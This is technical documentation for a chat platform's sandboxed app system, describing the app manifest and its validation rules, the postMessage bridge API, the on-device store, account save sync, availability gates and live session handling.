# Apps

An app is a small interactive thing, like a game room, that someone starts in a text or voice channel and others join. The platform owns everything around it (launcher, card, presence line, permissions, moderation); the app itself is a sandboxed bundle that talks to the page through a narrow message API.

This page covers the part that exists so far: the manifest every app ships, its validator, the presence line, and the bridge contract.

## The manifest

Every version of every app is described by one JSON file, `manifest.json`. An author writes the source shape (no hashes); the packager hashes the bundle and writes the built shape, which the server stores as it is and never takes from a client.

Fields, in the order they appear:

| Field | Meaning |
|---|---|
| `manifestVersion` | Version of the manifest format. Always `1` for now. |
| `id` | Permanent, globally unique app id (lowercase letters, digits, hyphens, 3 to 32 characters). Never reused. Ids starting with `pqp-` belong to the first-party publisher. |
| `version` | Semantic version of this build, without `+build` metadata (two builds that differ only there would be one version to SemVer but two strings to the pin). Two builds with the same id and version must be byte-identical. |
| `publisher` | The publisher that owns the id. `pqp` is first-party. |
| `platformApi` | Version of the sandbox message API the app is written against. Only `1` exists. |
| `name`, `description` | i18n keys for the display name and the one-line launcher description. |
| `icon` | One icon id from the pqp set (`APP_ICON_IDS`). Never an upload or a URL. |
| `category` | `game`, `tool` or `emulator`. `emulator` gets extra review and is first-party only. |
| `channelTypes` | Where the app can start: `text`, `voice`, or both. |
| `players` | `min`, `max` (players above it become spectators when `spectators` is true, otherwise the join is refused) and `maxSpectators` (default 50). |
| `requires` | Permission to start (`USE_APPS` or `MANAGE_CHANNELS`) and to join (`VIEW_CHANNEL` or `CONNECT`). |
| `capabilities` | What the app asks of the platform, shown in the join sheet. See below. |
| `hostBound` | When true the session's truth lives on the host's machine, so it ends after the host-gone grace instead of passing the host role on. |
| `state` | `maxBytes` of shared session state (0 to 16384), `maxWritesPerSecond` (1 to 10, default 10) and `writers` (`host` or `participants`, default `participants`). |
| `events` | Ephemeral relay limits per participant: `maxPerSecond` (0 to 20) and `maxBytes` (0 to 1024). |
| `presence` | i18n keys of the status line for someone in the app: `phrase` (has one `{name}`) and `short` (no placeholder). |
| `content` | `userText` and `userImages`: whether participants put content in the app that other people see. Drives the community lock. |
| `notice` | Optional i18n key of one line shown in the join sheet. |
| `entry` | `path` of the entry HTML in the bundle, plus `sha256` in the built shape. |
| `assets` | Optional big files the page hands to the sandbox on request: `name`, `path`, and in the built shape `sha256` and `bytes`. |
| `sandbox` | Optional narrow knobs over the fixed CSP: `wasm` (adds `wasm-unsafe-eval`), `blobWorkers` (adds `worker-src blob:`; not needed by Locadora, kept for apps that run their own workers, reviewed) and `localBlobs` (adds `connect-src blob:` only, never the network). There is no free-text CSP and no network knob. |
| `platforms` | Where it runs: `web`, `desktop`, `ios`, `android`. Default `web` and `desktop`. |
| `license` | `spdx` expression, `source` URL (https) and an optional `notices` path. |
| `store` | Optional listing fields: `summary`, `screenshots` (path, alt, and a hash in the built shape), `homepage`, `support`. |
| `i18n` | Strings for `pt-BR`, `en` and `es`, all three required. Plain text, 240 characters at most per value. |

Capabilities:

| Capability | Values |
|---|---|
| `identity` | `display` (name, avatar and a random per-session seat id) or `user-id` (also a stable per-app derived id, only for people who consent). |
| `share` | `none`, or `pane` to let the host screen-share the app pane (voice channels only). |
| `localFiles` | `allowed`, and when allowed the `accept` extensions and a `maxBytes`. The page opens the picker and reads the bytes; the file name never crosses and nothing is uploaded. |
| `deviceStore` | Optional (absent is not allowed): `{ allowed, maxBytes }`, `maxBytes` required when allowed and forbidden when not, at most 1 GiB. The app may keep named blobs on the person's own device through `store.*` (see "The device store"). The join sheet says "Guarda coisas neste aparelho", and because the server compares capabilities, a person who accepted an earlier version is asked again. |
| `peer` | `none` or `datachannel`. Only `none` is accepted on `platformApi` 1. |

## Rules beyond the schema

`validateAppManifest` runs the schema and then these rules. Each failure has a stable `code` and a `path`.

| Code | Rule |
|---|---|
| `players-range` | `players.max` is at least `players.min`. |
| `i18n-missing-key` | Every referenced key (name, description, notice, both presence keys, store summary, screenshot alt) exists in pt-BR, en and es. |
| `presence-placeholder` | `presence.phrase` has exactly one `{name}` and no other braces, in every locale. |
| `presence-short-placeholder` | `presence.short` has no `{`, in every locale. |
| `em-dash` | No i18n value contains an em dash. |
| `pt-br-voce` | No pt-BR value uses the word "você" or "voce" (pqp speaks "tu"). |
| `publisher-reserved-id` | An id starting with `pqp-` requires publisher `pqp`. |
| `publisher-emulator` | Category `emulator` requires publisher `pqp`. |
| `peer-unsupported` | `capabilities.peer` is `none` while `platformApi` is 1. |
| `local-files-accept-required`, `local-files-max-bytes-required` | When `localFiles.allowed` is true, `accept` and `maxBytes` are present. |
| `device-store-max-bytes-required`, `device-store-unexpected` | `deviceStore.maxBytes` is present when `deviceStore.allowed` is true and absent when it is false. |
| `local-files-unexpected` | When it is false, they are absent. |
| `share-needs-voice` | `share: "pane"` requires `voice` in `channelTypes`. |
| `state-writers-no-state` | `state.writers: "host"` with `state.maxBytes: 0` has nothing to write. |

Schema failures use `schema-unknown-key`, `schema-required`, `schema-type`, `schema-enum`, `schema-format`, `schema-range` and `schema-unique`.

## The presence line

`formatAppPresence(template, displayName)` puts a person's name into the app's translated phrase ("Raf tá na Locadora"). The name is untrusted text a stranger typed, so control characters and bidi override and isolate characters are removed, it is trimmed and capped at 32 characters, and the substitution is a plain splice: `$&` stays literal and a name containing `{name}` is not expanded. An empty name becomes `?`. `resolveAppPresence(manifest, locale, displayName)` picks the locale (exact, then base language, then English) and returns the `phrase` for places where the line stands alone and the `short` for places under a name that is already shown.

## The bridge

The bridge is the message API (v1, `APP_PLATFORM_API = 1`) between the pqp page, the host, and a sandboxed app frame. The app is untrusted. Contract: `packages/shared/src/apps/bridge.ts`. The WebSocket frames between the pqp client and the API are in `packages/shared/src/apps/frames.ts`, listed in the chat unions as the session engine ships them (see "Sessions").

### Handshake

Two messages travel on `window.postMessage`, nothing else does:

1. The app posts `{ pqp: "app-hello", platformApi: 1 }` to its parent.
2. The host answers `{ pqp: "app-port", platformApi: 1 }` and transfers one end of a `MessageChannel`.

The frame is an opaque origin, so there is no origin to compare. The host checks `event.source === iframe.contentWindow` and ignores every other message. The app checks that the port message came from `window.parent`. Everything after that is on the port.

**Strict toward the less trusted side, tolerant toward a newer peer.** Messages from the app (`app-hello`, every request) and client to server frames are strict: an unknown key is a rejection. Messages to the app (`app-port`, responses, pushes) and server to client frames use zod's default strip: an unknown key is dropped, never passed through. A field added later therefore does not make an app pinned to platform API 1, or an older client, reject the whole message, and a stripped key can never reach the app.

### App to host (requests, `{ id, type, ...params }`, `id` 1 to 32 characters)

- `participants.get`: the current participant list.
- `state.get`: the session state and its revision.
- `state.patch { patch, baseRev? }`: a JSON Merge Patch (RFC 7396) over the state. `baseRev` makes it conditional.
- `events.send { name, data }`: an ephemeral event for the others. `name` matches `/^[a-z][a-z0-9.-]{0,31}$/`.
- `assets.get { name }`: the bytes of one of the manifest's `assets[]`, checked by the host.
- `files.pickLocal`: the host opens the picker (the manifest decides accept list and size cap) and transfers the bytes. The file name never crosses: the answer is `{ bytes, ext }`, where `ext` is the lower-cased extension with its dot, taken from the manifest's accept list.
- `files.saveLocal { bytes, ext }`: the host hands the person a file (a download) and answers `null`. `ext` has to be on the platform's closed list (`APP_SAVE_LOCAL_EXTENSIONS`, today only `.locadora`) AND in the manifest's `localFiles.accept`, the bytes at most `localFiles.maxBytes`; otherwise `not-allowed`, `invalid` (empty) or `too-large`. The name of the file is the host's (`<app id>-<date>.<ext>`), never the app's. Three at once, then one every five seconds.
- `store.get { key }`, `store.put { key, bytes, meta? }`, `store.delete { key }`, `store.list { prefix }`, `store.usage`: the device store, below.
- `sync.status`, `sync.list { game }`, `sync.get { save }`, `sync.put { game, kind, slot, baseRev, bytes, thumb?, platform, core, coreVersion }`, `sync.delete { save }`, `sync.restore { save, baseRev }`, `sync.clear { game? }`: Saves na conta, Locadora only, below.
- `ui.resize { height }`: 120 to 2000 pixels.
- `ui.fullscreen { on }`
- `share.request { on }`: share the app pane through pqp's own flow (apps whose manifest allows it).
- `session.end`: host only.
- `ui.activity { state }`: what the person is doing, a closed enum `playing`, `paused` or `browsing` (a menu, a shelf, anything that is not a running game), answered `null`. The page uses it to pick a calm moment for something of its own (the guest player's sign-up card, never over `playing`); it carries nothing about what is on the screen. Additive on platform API 1: an older host answers `invalid`, which an app reads as "the page does not care". SDK: `activity.report(state)` from `connectWithSync()` (the Locadora-only module, so no other app's bytes change).
- `share.audio { rate, channels, samples }`: the app's own sound for a share of its pane, answered `null`. The frame is an opaque origin the page cannot tap, and the tab's sound is the wrong sound (it holds every voice of the call, which the people watching would hear come back), so the page asks for the sound with the host push `{ type: "share.audio", on }` (`true` while a share of the pane runs, `false` when it ends, and again to a frame that reloads mid-share) and the app answers with short blocks (float32, 8 to 96 kHz, mono or stereo, channels interleaved, at most 64 KiB, about 45 ms each). The page plays them into a track that rides with the share as its sound (`client/src/lib/apps/share-audio.ts`) and asks the browser for none. A block nobody asked for is dropped quietly, a flood is `rate-limited`. Additive on platform API 1: an older host answers `invalid` and the app stops. SDK: `shareAudio` from `connectWithSync()` (the Locadora-only module, so no other app's bytes change). Locadora taps its audio hub (`apps/locadora/src/audio.ts`) before the person's mute, so M silences the sharer's own speakers and not the share, while turbo above 3x silences both.

### The device store

`capabilities.deviceStore` lets an app keep named blobs on the person's own device (Locadora: ROMs it was handed, battery saves, save states, thumbnails, preferences). `platformApi` stays 1 because the requests are additive: an older host does not know them and answers `invalid` (the request union is strict), a current host answers `not-allowed` to an app that did not declare the capability, so an app falls back to memory on either.

| Request | Params | Result |
|---|---|---|
| `store.get` | `{ key }` | `{ bytes, meta } \| null` (bytes transferred; `meta` is `null` when none was stored) |
| `store.put` | `{ key, bytes, meta? }` | `{ usage }`, `too-large` when the value or the store with it would pass the cap |
| `store.delete` | `{ key }` | `null` |
| `store.list` | `{ prefix }` | `[{ key, size, meta, updatedAt }]`, by key, at most 500, no bytes |
| `store.usage` | none | `{ used, cap, persisted }` |

`usage` is `{ used, cap, persisted }` in every answer that carries it: `cap` is the manifest's `deviceStore.maxBytes`, `persisted` is whether the browser promised not to evict the store. Keys match `^[a-z0-9:._-]{1,128}$` (a `prefix` the same alphabet, 0 to 128 characters), `meta` is JSON of at most 2048 bytes, a value is an `ArrayBuffer` of at most 64 MiB whatever the cap. Locadora's keys: `rom:<sha>`, `meta:<sha>`, `sram:<sha>`, `state:<sha>:<slot>`, `thumb:<sha>:<slot>`, `art:<sha>`, `prefs`, `seen:onboarding`.

**Where it lives and who can reach it.** The host's own IndexedDB database `pqp-app-store`, ONE OBJECT STORE PER APP ID (`client/src/lib/apps/device-store.ts`). The store is opened with the id of the manifest the frame was loaded from and the manifest's cap; no message carries an app id or a store name (a request with an extra key is `invalid`), so app A cannot name app B's keys, and nothing in the database is read by pqp's own code or sent anywhere. Inside a store each key is two records (`v:<key>` the bytes, `m:<key>` size, meta and time), so a listing or the quota sum never loads a value. The cap is summed over the store at every put (a replaced value is not counted twice); puts of one store run one at a time, so two in flight cannot both fit; two tabs can race by at most one value, and the browser's own quota still applies (a refusal for room is `too-large`). `navigator.storage.persist()` is asked once, after the first put, not awaited. All five calls share one token bucket (30 a second, burst 60) because a read moves up to 64 MiB. A browser with no IndexedDB answers `unavailable`.

SDK: `app.store.get/put/delete/list/usage` and `app.files.saveLocal(bytes, ext)` in `@pqp/app-sdk` (`put` and `saveLocal` take an `ArrayBuffer` or a view and send a copy; the caller's buffer is not detached).

### Saves na conta (`sync.*`, Locadora only)

Behind the runtime flag `locadora_save_sync` (per server, default off), and only for `pqp-locadora`: a battery save or a save state, and its picture, kept on the person's account so the same game on another device finds it (`docs/EMULATOR_ROOM.md`, "Saves na conta", which also says what the server learns and the honest limits). It is not a manifest capability: the routes are Locadora's own, so the host answers `not-allowed` to every other app without a request leaving the page, and to a spectator. For Locadora it asks the API, with the session id of the host's own seat (no message names one); a 404 there (the flag off, no storage, no player seat) is `not-allowed` too, so an app that gets it keeps everything on the device and says nothing about an account.

| Request | Params | Result |
|---|---|---|
| `sync.status` | none | `{ mode, used, cap, device }`: `mode` is `on` or `read-only` (the flag went off; for 30 days the saves can still come back and be deleted), `device` is `computer`, `phone` or `tablet` |
| `sync.list` | `{ game }` | `{ entries: [{ id, kind, slot, rev, size, hash, savedAt, device, thisDevice, thumb, platform, core, coreVersion, history }] }` |
| `sync.get` | `{ save }` | `{ rev, bytes, thumb }` (transferred) |
| `sync.put` | `{ game, kind, slot, baseRev, bytes, thumb?, platform, core, coreVersion }` | `{ id, rev, used, cap }`, `stale-rev` when the account holds a newer rev, `too-large` past a cap or the quota |
| `sync.delete` | `{ save }` | `{ used, cap }` |
| `sync.restore` | `{ save, baseRev }` | `{ id, rev }`: the newest of the three older battery saves comes back |
| `sync.clear` | `{ game? }` | `{ deleted, used, cap }`: one game's saves, or every one |

`game` is the SHA-256 (hex) of the game file the app holds. It stays on the page: the host turns it into `HMAC-SHA256(salt, hash)` with the account's salt before it talks to the API, so the server never sees it. `kind` is `sram` (slot 0) or `state` (0 the autosave, 1 to 4 the manual slots); `bytes` at most 1 MiB (a battery save 256 KiB on the server), `thumb` at most 16 KiB. The save is named `save` and never `id`, which is the request's own. The bytes go to the bucket and back with presigned URLs, never through the API. Five calls a second (burst 20) on the page; the server has its own 30 writes a minute per account and 8 MB.

SDK: `connectWithSync()` (the same handshake as `connect()`, plus the port's `sync.*` calls) and `createSyncApi(client)`, in `packages/app-sdk/src/sync.ts`. A module of its own on purpose: every app's bundle carries `connect` and `createApp`, a released app's bytes may not change under its version, and an app that never imports this file builds byte for byte as before. Folding it into `PqpApp` waits for the next SDK change that bumps every app anyway.

The routes (`server/src/api/locadora-save-routes.ts`, all 404 unless the caller holds a player seat in a live Locadora session whose server has `apps`, `emulator_room` and `locadora_save_sync` on, and `S3_*` is set): `GET /api/apps/pqp-locadora/saves/status?sessionId=`, `GET .../saves?sessionId=&gameKey=`, `POST .../saves/upload` (presigned PUTs, 409 `stale_rev` with the row that is there, 413 `quota`), `POST .../saves/uploads/:uploadId/commit` (HEAD check, rev + 1), `GET .../saves/:saveId/download?sessionId=`, `POST .../saves/:saveId/restore`, `DELETE .../saves/:saveId?sessionId=`, `DELETE .../saves?sessionId=[&gameKey=]`. Contract: `packages/shared/src/apps/locadora-saves.ts`. The config entry carries `saveSync` (true only for Locadora where the flag is on), and the join sheet then says "Guarda teus saves na tua conta" and stops saying the saves stay only on the device.

### Host to app

Responses carry the request `id`, and a successful one also echoes the request `type`, so its `result` is read as the answer to that call and never guessed from its shape. A call with nothing to return (`events.send`, `session.end`) answers `result: null`: `{ id, ok: true, result }` or `{ id, ok: false, error }`, with `error` one of `not-allowed`, `not-host`, `too-large`, `rate-limited`, `stale-rev`, `cancelled`, `unavailable`, `ended`, `invalid`.

Pushes have no id:

- `hello`: platform version, app id and version, locale, theme, reduced motion, `self` (seat, role, host), connection, `guest: true` only in the signed-out guest player and `pendingFile: true` when that page already holds a file the person chose at the landing's door (see "Guest play"; both absent everywhere else, and an older app ignores them). Sent once after the port is handed over.
- `participants`: seat id, display name, avatar as a data URL (or null), role, host flag, `connection` (`present`, or `reconnecting` while the seat is held for its 90 second resume window), and `appUserId` only for people who consented. The same `connection` field is on the participants of `participants.get`, of the `app-session` frame and of the `channel-app` summary.
- `state { rev, value }`
- `event { fromSeatId, name, data }`
- `connection { status }`: `online` or `reconnecting`.
- `session.ended { reason }`: one of the `end_reason` values of the data model.
- `theme { theme }`: up to 64 CSS custom properties.
- `share { on }`: whether the pane is shared now, whoever started or stopped it (the app's own `share.request`, the strip's switch, the call bar's stop). Sent on every change, and once right after `hello` when the pane is already shared; only to an app whose manifest says `share: "pane"`, and an older app ignores it. The SDK keeps the last value and replays it to an `app.on("share")` registered later, so that first push is never lost.

### Caps

| What | Cap |
|---|---|
| State patch and state value | 16384 bytes serialized (`APP_STATE_MAX_BYTES`) |
| Event payload | 1024 bytes serialized (`APP_EVENT_MAX_BYTES`) |
| Events per participant | 20 per second (`APP_EVENT_MAX_PER_SECOND`) |
| State writes per session | 10 per second, coalesced (`APP_STATE_MAX_WRITES_PER_SECOND`) |
| JSON nesting | 32 levels |
| Participants in one push | 264 |
| Avatar data URL | 65536 characters |
| Avatars in one participant list | 4 MiB of characters in total (`APP_PARTICIPANTS_AVATAR_BUDGET_CHARS`); the host downsizes avatars until the list fits |
| Display name | 64 characters |

JSON values must survive `JSON.stringify` unchanged: no `undefined`, functions, `NaN`, `Infinity`, class instances or holes in arrays. Sizes are UTF-8 bytes of the serialized value, enforced by the schemas themselves.

### What the app never sees

A pqp user id, an email, a token, a server id or a channel id. It gets a display name, an avatar as a data URL, a random per-session seat id (16 to 32 characters of `A-Za-z0-9_-`), and, for people who ticked the consent box only, a per-app derived id. `bridge.test.ts` walks every bridge schema and fails if a key named `userId`, `user_id`, `email`, `token`, `serverId` or `channelId` appears on it. The WebSocket frames may carry user ids, because the page needs them to draw avatars; the page strips them before anything reaches the app.

## Writing an app

An app is a small web bundle that runs in a sandboxed frame (no network, no storage, an opaque origin) and talks to the pqp page through `@pqp/app-sdk`. The SDK has no runtime dependencies and does the handshake for you.

```ts
import { applyTheme, connect, PqpAppError } from "@pqp/app-sdk";

const app = await connect(); // app-hello / app-port, then the host's hello
applyTheme(app.hello.theme);
app.on("theme", applyTheme);

const label = document.querySelector("#count")!;
const render = ({ value }: { value: unknown }) => {
  label.textContent = String((value as { count?: number } | null)?.count ?? 0);
};
app.state.on(render); // register right after connect...
render(await app.state.get()); // ...and read the current value with get()

document.querySelector("#plus")!.addEventListener("click", async () => {
  const { rev, value } = await app.state.get();
  try {
    await app.state.patch({ count: ((value as { count?: number } | null)?.count ?? 0) + 1 }, { baseRev: rev });
  } catch (error) {
    if (!(error instanceof PqpAppError) || error.code !== "stale-rev") throw error; // somebody was faster: ignore
  }
});
app.events.on("ping", ({ data }) => console.log("ping from", data));
await app.events.send("ping", { hello: true });
```

What to know:

- `connect()` resolves with the app once the host's `hello` arrived (`app.hello`: platform version, app id and version, locale, theme, `self`). It rejects with `unavailable` when pqp does not answer in 15 seconds, and at once when the page is not inside a pqp frame. Call it once; a second call returns the same promise.
- Listeners (`participants.on`, `state.on`, `events.on(name, cb)`, `app.on("connection" | "theme" | "ended", cb)`) return an unsubscribe function. Register them right after `connect()` and use the `get` calls for the value from before. A push that arrives before a listener exists is not replayed.
- Every call returns a promise and rejects with a `PqpAppError` whose `code` is one of the bridge's codes (`not-allowed`, `not-host`, `too-large`, `rate-limited`, `stale-rev`, `cancelled`, `unavailable`, `ended`, `invalid`). A call the host does not answer within 15 seconds rejects with `unavailable`. After `ended` every call rejects with `ended`. A success the host sends must echo the request's `type` and carry the fields of its call (`events.send` and `end` answer `result: null`); a reply that names another call, omits the type or has a field of the wrong kind rejects with `unavailable`, so a write never looks done on the strength of someone else's answer.
- `events.send` and `end` resolve to `null`. `files.pickLocal()` resolves to `{ bytes, ext }`, or `null` when the person cancels. `assets.get(name)` resolves to an `ArrayBuffer` the host already checked against the manifest's hash.
- The app sees seat ids, display names and avatar data URLs, never pqp user ids. State is a JSON Merge Patch over one JSON value of at most 16 KB, events are at most 1 KB, and the manifest can lower both caps.
- Theme: the host sends up to 64 CSS custom properties. `applyTheme(theme)` writes them on the document element through the CSSOM, which the frame's `style-src 'self'` allows.

## Availability

An app may run in a place only when every gate holds. `appAvailability(serverId, appId, { channelType })` in `server/src/apps/availability.ts` answers `{ available, reason }`, and `reason` is the FIRST gate that fails, in this order:

| Reason | Gate |
|---|---|
| `flag-off` | The runtime flag `apps` is off for the server. |
| `not-live` | `apps.status` is not `live`, or the app has no current version. |
| `global-off` | `apps.global_enabled` (the operator's master switch) is off. |
| `not-allowed-here` | The operator did not release the app here: `server_apps.operator_enabled` is not TRUE for this server, and it has no default release to fall back on (see "The operator's release"). |
| `owner-off` | The server's owner set `server_apps.owner_enabled` to FALSE. The owner can only remove what the operator allowed. |
| `community-locked` | The server is a public community (`servers.is_community`) and the app has no `community_unlocked` safety decision. |
| `emulator-off` | `category: "emulator"` also needs the flag `emulator_room` on the server. |
| `channel-type` | The channel's type (`text` or `voice`) is not in the manifest's `channelTypes`. |
| `no-origin` | The deployment has no `APPS_ORIGIN`, so no app can run. |

### The operator's release

The operator gate (`not-allowed-here`) is one rule, `operatorReleased` in `availability.ts` (and `OPERATOR_RELEASED_SQL` where a statement decides in the database): **the server's own decision when there is one, otherwise the app's default.**

| `server_apps.operator_enabled` | `apps.default_operator_enabled` | Released here |
|---|---|---|
| TRUE | any | yes |
| FALSE | any | **no**, an explicit FALSE always wins |
| NULL or no row | FALSE (the column default) | no, exactly as before the column existed |
| NULL or no row | TRUE | yes, including a server created after the switch went on |

`default_operator_enabled` is the app-wide "released on every server that has not decided" switch. It moves only through `PUT /api/admin/apps` (`defaultOperatorEnabled: true | false`, audited as `default-operator`, no review needed: `status` and `global_enabled` still gate the app, and those do need an approved version). The catalog loader never sets it (insert-only, above), and the dev convenience does not either: it releases one server (the Sandbox), not every server. Every other gate is unchanged and in the same order: a public community is still `community-locked` until the app is `community_unlocked` however the app was released, and `owner-off`, `emulator-off`, `channel-type` and the `apps` flag read as before.

Everything that reads the release agrees with the rule: the config route's `available` (`evaluateAvailability`), a session start (the check and the insert's own gate), the sweep that ends sessions of an app that is no longer allowed (so turning the default off ends the sessions that stood on it within the sweep's interval, and an explicit OFF written for a server ends that server's at once), the owner's list and switch (`server_apps` has no row for a server released by the default, so the owner's first switch creates it), and the operator's counts: `serversOn` on `GET /api/admin/apps` and `enabledCount` on `GET /api/admin/app-servers` are the same number (explicit ONs, plus, with the default on, every server with no decision of its own, minus a public community while the app is locked for communities), and each server row carries `released`, the rule's answer for that row, beside the raw `operatorEnabled` (true, false or null). `GET /api/admin/app-servers?on=1` filters to released servers, defaults included.

"Desligar em todos" (`POST /api/admin/app-disable-everywhere`) turns the master switch AND the default off, so "off everywhere" stays true for a server created afterwards; turning the master back on does not bring the default back, it is its own switch. The per server rows are untouched.

D14: `appShareAllowed(serverId, app)` is true for every app except `category: "emulator"`, which also needs the flag `locadora_share` on the server (per server, default off, waiting for the lawyer's answer). The config carries it as `shareAllowed` and the session engine refuses `share.request` and spectator joins without it.

### The apps origin

`APPS_ORIGIN` names the separate, cookieless site that serves bundles (hosted: `https://pqp-apps.pages.dev`, local: `http://localhost:5175`). Unset, the config answers `origin: null` and every app is `no-origin`. Bundle addresses are `<origin>/<id>/<version>/<path>`, built by the server from the stored manifest, never from a request.

### The catalog

`server/src/apps/catalog.json` (`{ "apps": [ { "manifest": <built manifest>, "manifestSha256": "<hex>" } ] }`, written by the packager) is merged into `apps` and `app_versions` at boot by `loadAppCatalog`, on the API and the worker. The merge is insert-only: a new app arrives as `draft`, off everywhere, and a new version as `pending` review; the same (id, version) with a different `manifestSha256` is refused with a loud log; nothing ever changes the status, switches, review fields or `current_version` of an existing row, except that an app with no `current_version` gets the newest version the load inserted. Every insert writes an `app_admin_audit` row (`catalog-load`). The build copies the file into `dist/apps/`.

On a dev box only (`DEV_AUTH_BYPASS=true` and `NODE_ENV` not `production`) apps of the `pqp` publisher are made `live`, `global_enabled` and `community_unlocked` at load, and the dev seed releases them on its Sandbox server, so a local checkout needs no dashboard. Turn the platform itself on with `APPS=true` in `.env`, and set `APPS_ORIGIN`.

### The config route

`GET /api/apps/config?serverId=` (member of the server, otherwise 404) answers `{ enabled, origin, apps }`, typed by `appsConfigSchema` in `packages/shared/src/apps/config.ts`. With the flag off, or with no `serverId`, it is `{ enabled: false, origin: null, apps: [] }`. Each `live` app is listed with `available` and `reason`, the entry and asset URLs, `shareAllowed`, and only the i18n keys a client draws (name, description, notice, presence) in all three locales.

### Who may start

`USE_APPS` is on `@everyone` of every server created from now on (`PERMISSION_NEW_SERVER_EVERYONE`), and on the moderator, manager and admin staff roles, which is what a new server is seeded with. It is not in `PERMISSION_DEFAULT_EVERYONE`, so a community only has it when its owner grants it.

## Sessions

One live session per channel, decided by the partial unique index `idx_app_sessions_one_live_per_channel`. Code: `server/src/apps/sessions.ts` (start, end), `server/src/apps/summary.ts` (the summary read from the rows), `server/src/ws/apps.ts` (fan-out), routes in `server/src/api/app-routes.ts`. Everything is behind the `apps` flag: with it off for the server, every route below answers 404 and no frame is sent.

| Route | Answers |
|---|---|
| `POST /api/channels/:channelId/app-sessions` `{ appId }` | 201 with an `AppSessionSummary`. 404 channel unknown, not a server channel, not viewable, or flag off. 403 `app_unavailable` with `reason` (see Availability). 403 `cannot_start`. 409 `session_live` with `session`, the live one. 429 `rate_limited`. |
| `GET /api/channels/:channelId/app-session` | The channel's `AppSessionSummary`, or `null`. |
| `POST /api/app-sessions/:sessionId/end` | 200 `{ ended }`: `false` when it was already over. 403 `cannot_end`. |
| `GET /api/servers/:serverId/app-sessions` | `{ sessions: [{ channelId, session }] }` for every channel of the server the caller can VIEW. The client asks on server open and on socket reconnect; the `/ws` welcome carries none of it. |

A start checks, in order: the channel exists and the person can VIEW it; the flag; the app is available for the channel's type; the person holds the manifest's `requires.start` in THIS channel (USE_APPS always, so channel overwrites apply; `MANAGE_CHANNELS` on top when the manifest says so); no live session. In one transaction it inserts the session (`server_id` from the channel row, never from the request; the version pinned to `apps.current_version` at that instant) and a system message (`system_kind = 'app_session'`, body `<name> começou um app` for clients that do not know the kind), links it as `timeline_message_id`, and after the commit tells the channel (`message-broadcast`, then `channel-app`). The starter is host and is not joined.

An end (`endSessionRow`) sets `status = 'ended'`, `end_reason`, `ended_by`, clears the state to `{}`, writes `summary = { participants, durationSeconds }` and stamps everyone still seated as left. Who may end: the host (`host`), someone with MANAGE_CHANNELS in the channel (`moderator`), an instance moderator (`operator`); the system ends with the other reasons. Ending a session that is over is a 200 no-op that tells nobody.

Frames: `channel-app` `{ channelId, session: AppSessionSummary | null }` goes to every socket whose account can VIEW the channel (decision D13), on every instance, not only to sockets looking at the channel. A start and an end are sent at once and are never dropped; changes to a count are coalesced to one summary per 250 ms per channel. `app-ended` (reason and summary) goes to the sockets seated in the session AND to every other socket whose account can VIEW the channel, so the card on everybody's timeline turns into the quiet record. An app that leaves a small JSON object in `state.result` (a closed vote's tally, at most 512 compact bytes) has it copied into `summary.result` when the session ends, before the state is cleared; anything else is dropped. The timeline card is a message with `systemKind: "app_session"` and, on every read path (history, around, the single read, the live fan-out of the card), `appSession: { id, appId, appVersion, status, endReason, summary, startedBy }` joined through `app_sessions.timeline_message_id`, `null` once the session was retained away; search hits are snippets and carry no message payload. Row first, bus hint second: the bus carries only "this channel changed" and each instance reads the rows for its own sockets.

### Taking part: join, leave, state, events

The client frames (all strict, listed in `chatClientMessageSchema`): `app-join { sessionId, asSpectator? }`, `app-leave { sessionId }`, `app-state-patch { sessionId, baseRev?, patch }`, `app-event-send { sessionId, name, data }`. The server answers with `app-session`, `app-state`, `app-event`, `app-ended` and `app-error { sessionId, op, code }` (`full`, `not-allowed`, `ended`, `rate-limited`, `too-large`, `stale-rev`, `unavailable`). With the flag off for the session's server, or for a session that does not exist, a client frame is answered with nothing at all. The same holds for a frame from a socket that is not seated in the session (an `app-state-patch` or `app-event-send` after an end, or before a join): it is counted as dropped and answered with nothing, because with no seat there is no session on this process to read the flag from. Code: `server/src/ws/apps.ts` (handlers and fan-out), `server/src/apps/participants.ts` (the rows), `server/src/apps/state.ts` (the shared state).

- **Joining** (D13): VIEW_CHANNEL, plus CONNECT in a voice channel; a manifest's `requires.join: "CONNECT"` raises a text channel to the same. A person who may not is refused `not-allowed`. Over `players.max` the person is seated as a spectator if the app allows it and `maxSpectators` has room, else `full`; `asSpectator` asks for it with room to spare. D14: an `emulator` app admits spectators only where `locadora_share` is on (`not-allowed` for an explicit request, `full` when the seat was only a spillover). A person under a timeout is seated as a spectator, who writes and sends nothing. Joining takes the session row's lock, so two machines taking the last place give it to one of them.
- **Seats**: one row per person per session, however many tabs. The seat id is 22 random base64url characters and is the only identifier the app sees. A person already seated resumes the same seat id and role. `connection` is `reconnecting` while the seat is held.
- **The hold**: a socket closing with no other socket of that person seated holds the seat for 90 s (`orphaned_at`); `app-leave` releases it at once (`left_at`), and coming back after a leave keeps the seat id but not the place in line. Every 15 s each process sweeps ONLY the rows it owns (`instance_id`): a ghost (no socket in its map) is held, a held seat past 90 s is released. A close on a machine that no longer owns the row changes nothing, and a person whose seat another machine stamped as held while they still have a socket here takes it back at the next roster. Rows of a dead instance are not touched here (that is the global sweep, behind `otherLeasesTrustworthy`). A close can arrive while the same socket's `app-join` is still in flight (the close handler is not on the frame chain): `handleJoin` checks the socket (closed flag or `readyState !== 1`) before it writes the seat and again right after, with no await before registering it; a socket that is gone is never registered, and a seat already written for it is held like any other close (unless the person has another socket seated here). The roster also treats a gone socket as no evidence: it releases it through the close path, never lets it take a held seat back, holds the seat again if the socket dies while the reclaim write is in flight, and reads who is live from the sockets that remain, so one dying tab never erases another tab's evidence.
- **Roster**: every seated socket gets `app-session` again when anyone joins, leaves, is held or returns (coalesced to 250 ms), and the channel's viewers a fresh `channel-app`. The snapshot carries the state with its revision: a client applies the state in it only when `rev` is at least the one it holds.
- **State** (`app-state-patch`): JSON Merge Patch (RFC 7396) applied to the parsed state under the row's lock, `state_rev` bumped by one per write, the whole value broadcast as `app-state` (row first, bus hint second: the other machine reads the row). Writers: the manifest's `state.writers` (`host`, or `participants`, meaning players and the host, never spectators). `baseRev` is a compare-and-set (`stale-rev`) and is written alone and at once or refused as `rate-limited`. The cap is the manifest's `state.maxBytes` (at most 16 KB) on the compact `JSON.stringify` bytes of the merged parsed value, never the text the client sent. A string with U+0000 is refused (jsonb cannot store it). A session takes at most `state.maxWritesPerSecond` writes a second from one machine: patches arriving inside the window are applied one after the other in ONE write and one revision bump, so the last value wins and nothing composes inexactly. A patch that changes nothing writes nothing.
